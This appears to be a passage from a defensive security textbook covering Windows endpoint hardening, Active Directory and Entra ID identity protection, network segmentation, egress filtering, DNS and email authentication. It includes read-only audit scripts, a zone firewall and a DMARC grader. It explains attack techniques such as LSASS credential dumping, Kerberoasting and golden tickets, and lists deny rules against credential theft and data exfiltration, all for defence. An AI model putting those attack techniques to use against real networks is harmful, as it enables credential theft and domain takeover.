6. **(H)** Build a hardened Ubuntu virtual machine following Section 2.12, run Lynis before and after, and write a one-page report of the score change, what you applied and what you chose not to apply and why.


## Chapter 3. Hardening Windows and Identity

In most organisations, the real perimeter is identity. Attackers who steal one password, token or session can often walk in through the front door, and in a Windows network the prize is Active Directory, which controls every account and computer. This chapter hardens Windows endpoints and then the identity systems behind them: Active Directory, Microsoft Entra ID and the authentication methods people use every day.

Windows Group Policy, registry settings and PowerShell cmdlets in this chapter could not be run on the Linux test machine. Each PowerShell script was checked with the PowerShell 7.7 parser for syntax, and every setting follows Microsoft documentation, but test them on a pilot group of machines before rolling out. The Python review script was run, and its output is shown.

### 3.1 Start from a baseline

As with Linux, do not design your own standard. Use the **Microsoft Security Baselines**, published with the free Security Compliance Toolkit, or the **CIS Benchmarks** for Windows. Both come as Group Policy objects you can import, compare with Policy Analyzer and deploy through Group Policy or Microsoft Intune. Then add the settings below, which go beyond many default baselines and target the techniques attackers use most.

### 3.2 Remove local administrator rights

The single most effective Windows control is making sure normal users are not local administrators. Without admin rights, most malware cannot install drivers, disable security tools, dump credentials from memory or persist in system locations. When someone needs to install software, use a software portal or an elevation tool that grants admin rights for one approved action.

Every Windows machine also has a built-in local Administrator account. If all machines share its password, one compromised laptop gives the attacker every laptop. **Windows LAPS** (Local Administrator Password Solution), built into Windows 10 and 11 and Windows Server 2019 and later since the April 2023 updates, gives each machine a unique, random local admin password, rotates it on a schedule and stores it in Active Directory (encrypted) or Entra ID, readable only by authorised staff. Turn it on everywhere.

### 3.3 Protect credentials in memory

Windows keeps credential material in the memory of the **Local Security Authority Subsystem Service** (`lsass.exe`). Tools such as Mimikatz read it to steal password hashes and Kerberos tickets, then reuse them to move to other machines. Three layers protect it:

| Control | What it does | How to enable |
| --- | --- | --- |
| LSA protection (RunAsPPL) | Runs LSASS as a protected process, so ordinary code, even running as admin, cannot open its memory | Registry `HKLM\SYSTEM\CurrentControlSet\Control\Lsa`, DWORD `RunAsPPL` = 1, or the Group Policy setting; on by default on many new Windows 11 installations |
| Credential Guard | Moves secrets into an isolated, virtualisation-protected process that the normal kernel cannot read | Group Policy *Turn On Virtualization Based Security*; on by default on qualifying Windows 11 Enterprise and Education devices since version 22H2 |
| ASR rule: block credential stealing from LSASS | Microsoft Defender blocks untrusted processes from reading LSASS | Rule ID `9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2` |

Add privileged accounts to the **Protected Users** group in Active Directory. Its members cannot use NTLM, weak Kerberos encryption or cached credentials, which removes several credential-theft paths. Test first: some older services break.

### 3.4 Attack surface reduction and application control

Microsoft Defender's **attack surface reduction (ASR) rules** block behaviours that legitimate software rarely needs but attackers often use. Good first rules to enable:

| Rule | ID |
| --- | --- |
| Block credential stealing from LSASS | `9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2` |
| Block all Office applications from creating child processes | `d4f940ab-401b-4efc-aadc-ad5f3c50688a` |
| Block executable content from email client and webmail | `be9ba2d9-53ea-4cdc-84e5-9b1eeee46550` |
| Block abuse of exploited vulnerable signed drivers | `56a863a9-875e-4185-98a7-b882c64b5ce5` |

Turn each on in **audit mode** first, watch the events for a few weeks to find legitimate software that would break, add exclusions, then switch to block mode:

```powershell
# Audit mode first (action AuditMode), later Enabled (block). Not run here.
Add-MpPreference -AttackSurfaceReductionRules_Ids d4f940ab-401b-4efc-aadc-ad5f3c50688a `
                 -AttackSurfaceReductionRules_Actions AuditMode
```

**Application control** goes further: only approved programs may run at all. **App Control for Business** (formerly Windows Defender Application Control, WDAC) is the modern option and **AppLocker** the older one. Allowlisting is the strongest endpoint control there is, but it needs careful rollout. Start with servers and kiosks, which run few programs, before general desktops.

### 3.5 Network protocol hardening

Several old Windows protocols let an attacker on the local network capture or relay credentials. Turn them off or lock them down:

- **LLMNR and NetBIOS name service.** When DNS fails, Windows asks the local network who owns a name, and any machine can answer. Attackers answer every request and collect password hashes. Disable LLMNR with the Group Policy *Turn off multicast name resolution* and NetBIOS over TCP/IP in DHCP options or adapter settings.
- **SMB.** Remove SMBv1 completely. Require SMB signing, which stops relay attacks; Windows 11 version 24H2 and Windows Server 2025 require it by default. Block SMB (TCP 445) between workstations with the host firewall; laptops rarely need to share files with each other.
- **NTLM.** Kerberos is far stronger. Audit NTLM use (Group Policy *Network security: Restrict NTLM: Audit NTLM authentication in this domain*), move the systems that still need it to Kerberos, and restrict NTLM step by step. Microsoft has announced that NTLM is deprecated.
- **WPAD and IPv6 router advertisements** can be abused in similar ways. If you do not use WPAD, disable automatic proxy discovery; if you do not use IPv6 internally, either manage it properly or block rogue router advertisements on switches.

### 3.6 PowerShell

PowerShell is a powerful admin tool and so a favourite of attackers. Do not try to block it; administrators need it. Instead make it visible and limit what untrusted users can do with it:

- Turn on **script block logging** (event ID 4104 in `Microsoft-Windows-PowerShell/Operational`), which records the code PowerShell actually runs, even after an attacker's obfuscation is decoded. Chapter 5 covers collecting it.
- Turn on **module logging** and, for servers, **transcription** to a protected share.
- Remove **PowerShell 2.0**, which has no logging and lets attackers dodge everything above: `Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root`.
- With application control enforced, PowerShell runs untrusted scripts in **Constrained Language Mode**, which blocks most offensive techniques.

### 3.7 Disk encryption and updates

Turn on **BitLocker** with TPM protection on every laptop, and store recovery keys in Active Directory or Entra ID. Manage updates with Windows Update for Business, Intune or WSUS, and track compliance. Chapter 9 covers prioritising patches.

### 3.8 Checking an endpoint

This read-only script reports the settings from this chapter on one machine. It was checked for syntax with the PowerShell parser but not run, because the test machine was Linux. Run it from an elevated session on a test machine:

```powershell
# Test-EndpointBaseline.ps1: report key hardening settings on a Windows 10/11 host.
# Run in an elevated PowerShell session. Read-only: it changes nothing.
#Requires -RunAsAdministrator

function Get-RegValue($Path, $Name) {
    (Get-ItemProperty -Path $Path -Name $Name -ErrorAction SilentlyContinue).$Name
}

$results = [System.Collections.Generic.List[object]]::new()
function Add-Check($Name, $Pass, $Detail) {
    $results.Add([pscustomobject]@{ Check = $Name; Result = if ($Pass) { 'PASS' } else { 'FAIL' }; Detail = $Detail })
}

# 1. Local Administrators should hold only the built-in account and an admin group
$admins = Get-LocalGroupMember -SID 'S-1-5-32-544' | Select-Object -ExpandProperty Name
Add-Check 'Local Administrators membership' ($admins.Count -le 2) ($admins -join ', ')

# 2. LSA protection (RunAsPPL) stops untrusted code reading LSASS memory
$ppl = Get-RegValue 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'RunAsPPL'
Add-Check 'LSA protection (RunAsPPL)' ($ppl -in 1, 2) "RunAsPPL=$ppl"

# 3. Credential Guard running (Win32_DeviceGuard reports 1 in SecurityServicesRunning)
$dg = Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard
Add-Check 'Credential Guard running' ($dg.SecurityServicesRunning -contains 1) "Services=$($dg.SecurityServicesRunning -join ',')"

# 4. LLMNR disabled by policy
$llmnr = Get-RegValue 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient' 'EnableMulticast'
Add-Check 'LLMNR disabled' ($llmnr -eq 0) "EnableMulticast=$llmnr"

# 5. SMBv1 server disabled
$smb = Get-SmbServerConfiguration
Add-Check 'SMBv1 server disabled' (-not $smb.EnableSMB1Protocol) "EnableSMB1Protocol=$($smb.EnableSMB1Protocol)"
Add-Check 'SMB server signing required' ($smb.RequireSecuritySignature) "RequireSecuritySignature=$($smb.RequireSecuritySignature)"

# 6. PowerShell script block logging
$sbl = Get-RegValue 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' 'EnableScriptBlockLogging'
Add-Check 'PowerShell script block logging' ($sbl -eq 1) "EnableScriptBlockLogging=$sbl"

# 7. Attack surface reduction: LSASS credential theft rule in block mode (action 1)
$mp = Get-MpPreference
$lsassRule = '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2'
$idx = [array]::IndexOf(@($mp.AttackSurfaceReductionRules_Ids), $lsassRule)
$action = if ($idx -ge 0) { @($mp.AttackSurfaceReductionRules_Actions)[$idx] } else { 'not set' }
Add-Check 'ASR: block credential theft from LSASS' ($action -eq 1) "Action=$action"

# 8. BitLocker on the system drive
$bl = Get-BitLockerVolume -MountPoint $env:SystemDrive
Add-Check 'BitLocker on system drive' ($bl.ProtectionStatus -eq 'On') "ProtectionStatus=$($bl.ProtectionStatus)"

$results | Format-Table -AutoSize
if ($results.Result -contains 'FAIL') { exit 1 }
```

At scale you would not run a script on each machine. Intune compliance policies, Defender for Endpoint's security recommendations and Group Policy reporting do the same job across the fleet. Small scripts like this are still useful for spot checks and incident triage.

### 3.9 Active Directory: protect the crown jewels

Active Directory (AD) holds the keys to every Windows system. Most serious intrusions in Windows networks end with the attacker becoming a **Domain Admin**, at which point they own everything. Defending AD comes down to a few ideas.

**Tier your administration.** Separate admin accounts by what they control. The systems that control identity (domain controllers, AD itself, the PKI, Entra Connect, the backup system for domain controllers) are **Tier 0**, called the *control plane* in Microsoft's Enterprise Access Model. Tier 0 accounts must only ever log on to Tier 0 systems. If a Domain Admin signs in to an ordinary workstation, their credentials are left on that machine for an attacker to steal. Microsoft's model formalises this as control, management and data/workload planes, with a matching *user access* path; the principle is the same.

**Use separate admin accounts.** Each administrator has a normal account for email and browsing and a separate admin account (for example `adm.jsmith`) used only for admin work, ideally from a **privileged access workstation** (PAW), a locked-down machine used for nothing else.

**Keep privileged groups tiny.** Domain Admins, Enterprise Admins and Schema Admins should be nearly empty. Use just-in-time elevation where possible, so accounts hold privilege for hours, not years.

**Fix service accounts.** Service accounts often have old, never-changing passwords and too many rights. Any account with a **service principal name** (SPN) can be targeted by *Kerberoasting*: any domain user can request a ticket encrypted with that account's password hash and crack it offline. Use **group managed service accounts** (gMSAs), whose 120-character passwords Windows rotates automatically, and make sure any remaining service account has a long random password and only the rights it needs.

**Turn on Kerberos pre-authentication everywhere.** Accounts with "Do not require Kerberos preauthentication" set can be attacked offline (*AS-REP roasting*). There is almost never a reason for it.

**Reset the KRBTGT account password** periodically and after any suspected domain compromise. KRBTGT signs every Kerberos ticket; an attacker who has its hash can forge tickets for any account (a *golden ticket*). Reset it twice, with time for replication in between, because AD keeps the previous password valid.

**Audit with defender tools.** PingCastle produces a free AD health and risk report. BloodHound, also used by attackers, maps the paths from ordinary users to Domain Admin through group memberships, sessions and permissions; defenders use it to find and cut those paths first.

### 3.10 Worked example: reviewing AD accounts

Exporting account data and reviewing it offline is a quick way to find risky accounts. This PowerShell exports the fields we need (checked with the parser, not run here):

```powershell
# Export-ADUsers.ps1: export account data for offline review (needs the ActiveDirectory module).
Import-Module ActiveDirectory
$props = 'LastLogonDate','PasswordNeverExpires','PasswordLastSet','adminCount',
         'servicePrincipalName','DoesNotRequirePreAuth','MemberOf'
Get-ADUser -Filter * -Properties $props |
    Select-Object SamAccountName, Enabled,
        @{n='LastLogonDate';   e={ if ($_.LastLogonDate)   { $_.LastLogonDate.ToString('s') } }},
        @{n='PasswordLastSet'; e={ if ($_.PasswordLastSet) { $_.PasswordLastSet.ToString('s') } }},
        PasswordNeverExpires, adminCount, DoesNotRequirePreAuth,
        @{n='SPNs';   e={ $_.servicePrincipalName -join ';' }},
        @{n='Groups'; e={ ($_.MemberOf | ForEach-Object { ($_ -split ',')[0] -replace '^CN=' }) -join ';' }} |
    Export-Csv -Path .\ad_users.csv -NoTypeInformation -Encoding UTF8
```

The Python script below reads the export and flags stale accounts, roastable accounts and weak practice around privileged accounts. It runs anywhere, so the review can happen away from the domain:

```python
#!/usr/bin/env python3
"""ad_account_review.py: flag risky Active Directory accounts from a CSV export.

Usage: python3 ad_account_review.py ad_users.csv [--as-of 2026-12-23]
"""
import argparse
import csv
from datetime import datetime, timedelta

PRIVILEGED_GROUPS = {"Domain Admins", "Enterprise Admins", "Schema Admins",
                     "Administrators", "Account Operators", "Backup Operators",
                     "Server Operators", "Print Operators"}
STALE_DAYS = 90
OLD_PASSWORD_DAYS = 365


def parse_time(value):
    return datetime.fromisoformat(value) if value else None


def review(row, as_of):
    findings = []
    if row["Enabled"] != "True":
        return findings                      # disabled accounts: review separately
    groups = set(filter(None, row["Groups"].split(";")))
    privileged = bool(groups & PRIVILEGED_GROUPS) or row["adminCount"] == "1"
    last_logon = parse_time(row["LastLogonDate"])
    pwd_set = parse_time(row["PasswordLastSet"])

    if last_logon is None or as_of - last_logon > timedelta(days=STALE_DAYS):
        findings.append(("MEDIUM", f"stale: no logon in {STALE_DAYS}+ days"))
    if row["DoesNotRequirePreAuth"] == "True":
        findings.append(("HIGH", "Kerberos pre-auth disabled (AS-REP roastable)"))
    if row["SPNs"]:
        level = "HIGH" if privileged else "MEDIUM"
        findings.append((level, "has SPN (Kerberoastable)" + (" and is privileged" if privileged else "")))
    if privileged and row["PasswordNeverExpires"] == "True":
        findings.append(("HIGH", "privileged account with non-expiring password"))
    if privileged and pwd_set and as_of - pwd_set > timedelta(days=OLD_PASSWORD_DAYS):
        findings.append(("HIGH", f"privileged password older than {OLD_PASSWORD_DAYS} days"))
    if privileged and not row["SamAccountName"].startswith(("adm.", "Administrator")):
        findings.append(("MEDIUM", "privileged but not a dedicated admin account"))
    return findings


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("csv_file")
    ap.add_argument("--as-of", default=datetime.now().strftime("%Y-%m-%d"))
    args = ap.parse_args()
    as_of = datetime.fromisoformat(args.as_of)

    order = {"HIGH": 0, "MEDIUM": 1}
    rows = []
    with open(args.csv_file, newline="", encoding="utf-8-sig") as f:
        for row in csv.DictReader(f):
            for level, text in review(row, as_of):
                rows.append((order[level], row["SamAccountName"], level, text))
    for _, user, level, text in sorted(rows):
        print(f"{level:<7}{user:<15}{text}")
    print(f"\n{len(rows)} finding(s)")


if __name__ == "__main__":
    main()
```

We ran it against a small sample export of eight accounts:

```text
$ python3 ad_account_review.py ad_users.csv --as-of 2026-12-23
HIGH   Administrator  privileged account with non-expiring password
HIGH   Administrator  privileged password older than 365 days
HIGH   svc_backup     privileged account with non-expiring password
HIGH   svc_backup     privileged password older than 365 days
HIGH   svc_sql        has SPN (Kerberoastable) and is privileged
HIGH   svc_sql        privileged account with non-expiring password
HIGH   svc_sql        privileged password older than 365 days
HIGH   test.user      Kerberos pre-auth disabled (AS-REP roastable)
MEDIUM b.lee          stale: no logon in 90+ days
MEDIUM svc_backup     privileged but not a dedicated admin account
MEDIUM svc_sql        privileged but not a dedicated admin account
MEDIUM test.user      stale: no logon in 90+ days

12 finding(s)
```

Reading the results like an analyst:

- `svc_sql` is the worst finding: a Domain Admin with an SPN and a password from 2018. Any domain user could request its ticket and crack the password offline, and the result would be full domain control. Fix it first: replace it with a gMSA, or remove it from Domain Admins and give it a long random password.
- `svc_backup` is in Backup Operators, which can read every file on a domain controller, including the AD database. Treat it as Tier 0.
- `test.user` is a forgotten test account with pre-authentication disabled. Disable it today.
- The built-in `Administrator` account's 2019 password should be rotated and the account kept for emergencies only.

Two caveats. `LastLogonDate` comes from the `lastLogonTimestamp` attribute, which replicates only about every 9 to 14 days, so treat "stale" as approximate. And `adminCount = 1` stays set after someone leaves an admin group, so it can flag former admins; that is still worth reviewing.

### 3.11 Authentication: passwords and MFA

**Passwords.** NIST SP 800-63B (Revision 4, 2025) reflects what decades of research show: length beats complexity. Require long passwords (at least 15 characters where a password is the only factor), check new passwords against lists of breached and common passwords, do not force periodic changes without evidence of compromise, and do not impose composition rules such as "one symbol". Encourage a password manager. In AD, use fine-grained password policies to require longer passwords for admin accounts, and Microsoft Entra Password Protection to block common and banned passwords.

**MFA.** Multi-factor authentication stops most attacks that use stolen passwords, but not all MFA is equal:

| Method | Phishing resistant? | Notes |
| --- | --- | --- |
| SMS or voice codes | No | Vulnerable to SIM swapping and phishing; better than nothing |
| Authenticator app codes (TOTP) | No | A phishing site can relay the code in real time |
| Push approval | No | Vulnerable to *MFA fatigue* (repeated prompts until the user taps Approve); require number matching |
| FIDO2 security keys and passkeys | Yes | The key checks the website's identity, so a fake site gets nothing usable |
| Windows Hello for Business, smart cards | Yes | Bound to the device and the real sign-in service |

Use phishing-resistant methods for administrators first, then everyone. Attackers have moved to **adversary-in-the-middle** phishing kits that proxy the real sign-in page and steal the session cookie after MFA succeeds; only phishing-resistant methods stop those.

### 3.12 Cloud identity: Microsoft Entra ID

Most organisations now run a hybrid of on-premises AD and a cloud identity provider such as **Microsoft Entra ID** (formerly Azure AD), Okta or Google. The same principles apply, with cloud-specific controls:

- **Conditional Access** policies decide each sign-in based on user, device, location, application and risk. Core policies: require MFA for all users; require phishing-resistant MFA for admins; block legacy authentication protocols, which cannot do MFA; require a compliant device for sensitive applications.
- **Privileged Identity Management** (PIM) makes admin roles *eligible* rather than permanent. Administrators activate a role for a few hours, with MFA and a reason, and every activation is logged.
- **Break-glass accounts.** Keep two emergency Global Administrator accounts that are excluded from Conditional Access, have long random passwords and FIDO2 keys stored in a safe, and raise an alert whenever they sign in.
- **Entra Connect** synchronises on-premises AD to Entra ID. The server running it is Tier 0: whoever controls it can control both directories.
- **Application consent.** Attackers trick users into granting a malicious app access to their mailbox. Restrict user consent to verified publishers and low-risk permissions, and review existing app grants.

### Key points

- Remove local admin rights and use Windows LAPS for unique local admin passwords.
- Protect LSASS with LSA protection, Credential Guard and the ASR rule, and put admins in Protected Users.
- Roll out ASR rules and application control in audit mode first, then enforce.
- Disable LLMNR, NetBIOS name service and SMBv1, require SMB signing and reduce NTLM.
- Tier your administration: Tier 0 credentials never touch lower-tier machines. Use separate admin accounts and PAWs.
- Fix service accounts (gMSAs, no privileged SPNs) and turn on Kerberos pre-authentication everywhere.
- Long passwords checked against breach lists, plus phishing-resistant MFA, stop most identity attacks.

### Exercises

1. **(E)** Why is a shared local Administrator password across all laptops dangerous, and what built-in feature fixes it?
2. **(E)** Put these MFA methods in order from weakest to strongest against phishing: push approval with number matching, SMS code, FIDO2 security key, authenticator app code.
3. **(M)** A Domain Admin regularly logs on to their everyday laptop to fix printer problems. Explain the risk using the tier model, and propose a better arrangement.
4. **(M)** Extend `ad_account_review.py` to flag enabled accounts whose `PasswordLastSet` is empty, which can mean the account was created with no password ever set. Add a sample row and show the output.
5. **(M)** Write the steps to roll out the ASR rule "Block all Office applications from creating child processes" to 2,000 workstations with minimal disruption.
6. **(H)** Design a Conditional Access policy set for a 500-person company that uses Entra ID, with at least five policies. For each, give users, conditions, controls and the attack it stops.


## Chapter 4. Network Defense and Segmentation

A flat network, where every device can talk to every other device, turns one infected laptop into a company-wide incident. This chapter shows how to divide a network into zones, control what crosses between them, restrict traffic leaving the network and protect the services every attack touches: DNS, email and remote access.

### 4.1 Why segmentation matters

Ransomware groups follow a predictable path: get a foothold on one machine, steal credentials, move sideways to servers and domain controllers, then encrypt everything at once. Each step needs network access. **Segmentation** divides the network into zones and only allows the traffic each zone needs, so a compromised device can reach very little.

Good segmentation:

- limits **lateral movement**, the attacker's spread from machine to machine,
- shrinks the set of systems in scope for compliance rules such as PCI DSS,
- contains devices you cannot secure well, such as printers, cameras and old industrial equipment,
- creates **choke points** where traffic can be logged and inspected.

### 4.2 Designing zones

Group systems by function and trust, not by department. A typical small or medium organisation needs these zones:

| Zone | Contents | May reach |
| --- | --- | --- |
| Internet edge (DMZ) | Public web servers, mail gateway, VPN concentrator | Specific internal services they need, nothing else |
| Users | Staff laptops and desktops | Internet via proxy, internal apps on their ports |
| Servers | File, application and database servers | Each other only as applications require |
| Identity (Tier 0) | Domain controllers, identity servers | Only what AD needs; admin access only from management |
| Management | Admin workstations, jump hosts, switch and hypervisor management | Admin ports on other zones |
| IoT and guest | Printers, cameras, smart TVs, visitors | Internet only |
| Backup | Backup servers and storage | Pull from servers; nothing reaches it except management |

Two principles make the design work. First, **deny by default**: traffic between zones is blocked unless a rule allows it for a stated reason. Second, **document every rule** with an owner and a purpose, and review rules at least yearly. Firewall rule sets decay into "allow any" faster than anyone expects.

The backup zone deserves special care. Ransomware groups delete or encrypt backups before they encrypt production. Backups that the production network can reach, using credentials stored in production AD, are not safe. Keep at least one copy **immutable** (write-once storage or object lock) or **offline**, managed with separate credentials.

### 4.3 Worked example: a zone firewall

Here is a zone firewall for a small office router with four VLANs, written in nftables so it can be checked on any Linux machine. Users reach the internet only through a web proxy and resolve names only through the internal DNS resolver. IoT devices can fetch firmware updates but never touch other internal zones. Only the management VLAN can open admin connections.

```text
#!/usr/sbin/nft -f
# Zone firewall for a small office router with four VLANs.
# Traffic between zones is denied unless a rule below allows it.
flush ruleset

define IF_WAN     = "eth0"
define IF_USERS   = "vlan10"    # 10.0.10.0/24  staff laptops
define IF_SERVERS = "vlan20"    # 10.0.20.0/24  internal servers
define IF_MGMT    = "vlan30"    # 10.0.30.0/24  admin workstations, switch management
define IF_IOT     = "vlan40"    # 10.0.40.0/24  printers, cameras, TVs

define DNS_RESOLVER = 10.0.20.53
define PROXY        = 10.0.20.80

table inet zonefw {
    chain forward {
        type filter hook forward priority filter; policy drop;

        ct state established,related accept
        ct state invalid drop

        # Users: web only through the proxy, DNS only to our resolver, two internal apps
        iifname $IF_USERS ip daddr $PROXY tcp dport 3128 accept
        iifname $IF_USERS ip daddr $DNS_RESOLVER udp dport 53 accept
        iifname $IF_USERS ip daddr $DNS_RESOLVER tcp dport 53 accept
        iifname $IF_USERS oifname $IF_SERVERS tcp dport { 443, 993 } accept

        # Servers: the proxy and resolver may reach the internet; nothing else may
        iifname $IF_SERVERS ip saddr { $PROXY, $DNS_RESOLVER } oifname $IF_WAN accept

        # Management: admins may reach everything internal for SSH, RDP and HTTPS
        iifname $IF_MGMT oifname { $IF_USERS, $IF_SERVERS, $IF_IOT } tcp dport { 22, 443, 3389 } accept

        # IoT: internet for firmware updates only, never other internal zones
        iifname $IF_IOT oifname $IF_WAN tcp dport 443 accept

        # Block and log direct outbound DNS and SMB from any internal zone
        oifname $IF_WAN udp dport 53 log prefix "egress-dns-bypass: " drop
        oifname $IF_WAN tcp dport 445 log prefix "egress-smb: " drop

        # Everything else: log a sample, then the policy drops it
        limit rate 10/minute log prefix "zonefw-drop: "
    }
}
```

```text
$ sudo nft -c -f zones.nft && echo "nft -c: OK"
nft -c: OK
```

Notice what this design gives the defender:

- A laptop infected with malware that tries to reach its controller directly over HTTPS has no route out. It must use the proxy, which logs and filters every request.
- Malware that tries to use its own DNS server, for example to tunnel data over DNS, is blocked and logged by the `egress-dns-bypass` rule.
- A compromised camera cannot scan or attack anything internal.
- The SMB rule stops data being exfiltrated over Windows file sharing and stops users leaking NTLM hashes to attacker servers on the internet.

In a commercial firewall the same design is expressed as zones and policies, but the logic is identical. Write it down this way first; it makes the vendor configuration easier to review.

### 4.4 Microsegmentation and zero trust networking

VLANs and zone firewalls are coarse. **Microsegmentation** applies policy per workload: each server or container gets rules about exactly which other workloads may connect to it. It is usually done with host firewalls managed centrally, cloud security groups (Chapter 11), Kubernetes network policies or dedicated products.

A practical middle step is **host firewalls on every workstation that block inbound connections from other workstations**. Laptops almost never need to accept connections from each other, yet that is exactly how attackers spread with SMB, RDP and WinRM. One Group Policy rule closes the path.

**Zero trust network access** (ZTNA) replaces the traditional VPN. Instead of putting a remote user's laptop onto the internal network, a broker checks identity and device health and then connects the user to one application at a time. The user never gets network-level access to anything they were not granted.

### 4.5 Egress filtering

Most defenders filter traffic coming in and let anything go out. Attackers rely on this: malware calls home, and stolen data leaves, over outbound connections. **Egress filtering** controls outbound traffic:

- Servers should reach only the specific external services they need: update repositories, partner APIs. Most servers need no general internet access at all.
- User web traffic goes through a **forward proxy** or secure web gateway that logs every request, blocks known-bad and newly registered domains, and can enforce authentication.
- Block outbound protocols that should never leave: SMB (445), RDP (3389), direct DNS from anything except your resolvers, SMTP (25) from anything except mail servers.
- Alert on large or unusual outbound transfers, a sign of exfiltration (Chapter 7).

**TLS inspection** at the proxy lets you see inside encrypted traffic, but it is intrusive, breaks some applications and certificate pinning, and raises privacy and legal questions. Many organisations inspect selectively (uncategorised and high-risk sites) and exempt banking and health sites. Even without inspection, the proxy still sees the destination host name, the server certificate and the volume of traffic, which is enough for much detection work.

### 4.6 DNS: the network's most useful log

Almost every connection starts with a DNS lookup, including malware calling home. That makes DNS both a control point and a rich source of evidence.

- **Force all clients to use your resolvers** and block other DNS at the firewall (as in Section 4.3). Watch for DNS over HTTPS (DoH) from browsers and malware, which bypasses this; set browser policy to use your resolver or disable DoH, and block known public DoH endpoints at the proxy.
- **Use protective DNS.** Resolvers that refuse to resolve known malicious, phishing and newly registered domains stop many attacks before a connection is made. Many national cyber agencies and commercial providers offer them; Quad9 is a free public example.
- **Log every query** with client IP, name, type and answer. DNS logs answer the most common incident question: "which machines talked to this bad domain, and when?"
- **Detect DNS tunnelling.** Long, random-looking subdomains, very high query rates to one domain and lots of TXT queries suggest data being smuggled through DNS. Chapter 7 shows detection code.
- **Sinkhole** known-bad domains by answering with an internal IP, so infected machines reveal themselves by connecting to it.

Protect your own domains too: lock registrar accounts with MFA and registry lock, sign zones with **DNSSEC** where your registrar supports it, and remove dangling records that point at cloud resources you no longer own, which attackers can claim to host content under your name (subdomain takeover).

### 4.7 Email security

Email is still the most common way attacks begin, through phishing, malicious attachments and business email compromise. Layer the defenses:

- **Filtering**: a secure email gateway or your provider's built-in protection scans attachments in a sandbox, rewrites and checks links at click time, and flags external senders.
- **Authentication of senders**: SPF, DKIM and DMARC stop attackers sending mail that claims to come from *your* domain.
- **User reporting**: a one-click "report phishing" button feeds suspicious mail to the security team, and fast reporting shortens incidents.
- **Phishing-resistant MFA** (Chapter 3), so a stolen password is not enough.

The three sender-authentication standards work together:

| Standard | What it does | Published as |
| --- | --- | --- |
| SPF | Lists the servers allowed to send mail for the domain | TXT record on the domain: `v=spf1 ... -all` |
| DKIM | The sending server signs each message; receivers check the signature against a public key | TXT record at `selector._domainkey.domain` |
| DMARC | Tells receivers what to do when SPF and DKIM fail or do not match the visible From address, and where to send reports | TXT record at `_dmarc.domain`: `v=DMARC1; p=reject; rua=mailto:...` |

Roll out DMARC in stages: start at `p=none` with reporting, use the reports to find every legitimate service that sends as your domain (marketing platforms, ticketing systems, payroll) and fix their SPF and DKIM, then move to `p=quarantine` and finally `p=reject`. Since 2024, large mailbox providers such as Google and Yahoo require bulk senders to publish DMARC, so this is no longer optional for many organisations.

This script grades SPF and DMARC records. It takes the record text as input, so it runs offline; in practice you fetch the records with `dig`:

```python
#!/usr/bin/env python3
"""dmarc_check.py: grade SPF and DMARC records for a domain.

Records are passed as text so the script works offline; in practice fetch them with
  dig +short TXT example.com          (SPF is the record starting v=spf1)
  dig +short TXT _dmarc.example.com   (DMARC)
"""
import re
import sys


def parse_tags(record):
    tags = {}
    for part in record.split(";"):
        if "=" in part:
            key, value = part.split("=", 1)
            tags[key.strip().lower()] = value.strip()
    return tags


def mechanism(term):
    """'include:x' -> 'include', 'a/24' -> 'a', 'redirect=x' -> 'redirect'."""
    return re.split(r"[:=/]", term.lstrip("+-~?"))[0]


def check_spf(spf):
    issues = []
    terms = spf.split()
    if not terms or terms[0] != "v=spf1":
        return ["not an SPF record"]
    lookups = sum(1 for t in terms if mechanism(t) in
                  ("include", "a", "mx", "ptr", "exists", "redirect"))
    if lookups > 10:
        issues.append(f"{lookups} DNS-lookup terms (limit is 10: SPF will fail)")
    final = terms[-1]
    if final in ("+all", "all"):
        issues.append("ends in +all: anyone may send as this domain")
    elif final == "?all":
        issues.append("ends in ?all: neutral, gives no protection")
    elif final == "~all":
        issues.append("ends in ~all (soft fail): acceptable while DMARC enforces")
    elif final != "-all":
        issues.append("no 'all' term at the end")
    return issues


def check_dmarc(dmarc):
    tags = parse_tags(dmarc)
    if tags.get("v") != "DMARC1":
        return ["not a DMARC record"]
    issues = []
    policy = tags.get("p", "")
    if policy == "none":
        issues.append("p=none: monitoring only, spoofed mail is still delivered")
    elif policy == "quarantine":
        issues.append("p=quarantine: good; move to reject once reports are clean")
    elif policy != "reject":
        issues.append("missing or invalid p= tag")
    if tags.get("pct", "100") != "100":
        issues.append(f"pct={tags['pct']}: policy applies to only part of the mail")
    if "rua" not in tags:
        issues.append("no rua= address: you will get no aggregate reports")
    if tags.get("sp") == "none":
        issues.append("sp=none: subdomains can be spoofed")
    return issues


def grade(domain, spf, dmarc):
    print(f"== {domain}")
    for label, issues in (("SPF", check_spf(spf)), ("DMARC", check_dmarc(dmarc))):
        if not issues:
            print(f"  {label:<6}OK")
        for issue in issues:
            print(f"  {label:<6}{issue}")


if __name__ == "__main__":
    grade("good.example",
          "v=spf1 include:_spf.google.com -all",
          "v=DMARC1; p=reject; rua=mailto:dmarc-reports@good.example")
    grade("weak.example",
          "v=spf1 a mx include:mailer.example ?all",
          "v=DMARC1; p=none")
    grade("open.example",
          "v=spf1 +all",
          "v=DMARC1; p=quarantine; pct=25; sp=none; rua=mailto:d@open.example")
    sys.exit(0)
```

```text
$ python3 dmarc_check.py
== good.example
  SPF   OK
  DMARC OK
== weak.example
  SPF   ends in ?all: neutral, gives no protection
  DMARC p=none: monitoring only, spoofed mail is still delivered
  DMARC no rua= address: you will get no aggregate reports
== open.example
  SPF   ends in +all: anyone may send as this domain
  DMARC p=quarantine: good; move to reject once reports are clean
  DMARC pct=25: policy applies to only part of the mail
  DMARC sp=none: subdomains can be spoofed
```

The second domain is typical of organisations that "set up DMARC" years ago and never finished: the policy is still `none`, so spoofed mail is delivered, and with no `rua` address nobody receives the reports that would show it. Parked domains that never send mail should publish `v=spf1 -all` and `v=DMARC1; p=reject`, because attackers love to spoof them.

### 4.8 Remote access

Internet-facing remote access is one of the top ways ransomware groups get in. VPN appliances, remote desktop gateways and file-transfer servers are attacked within hours of a new vulnerability being published.

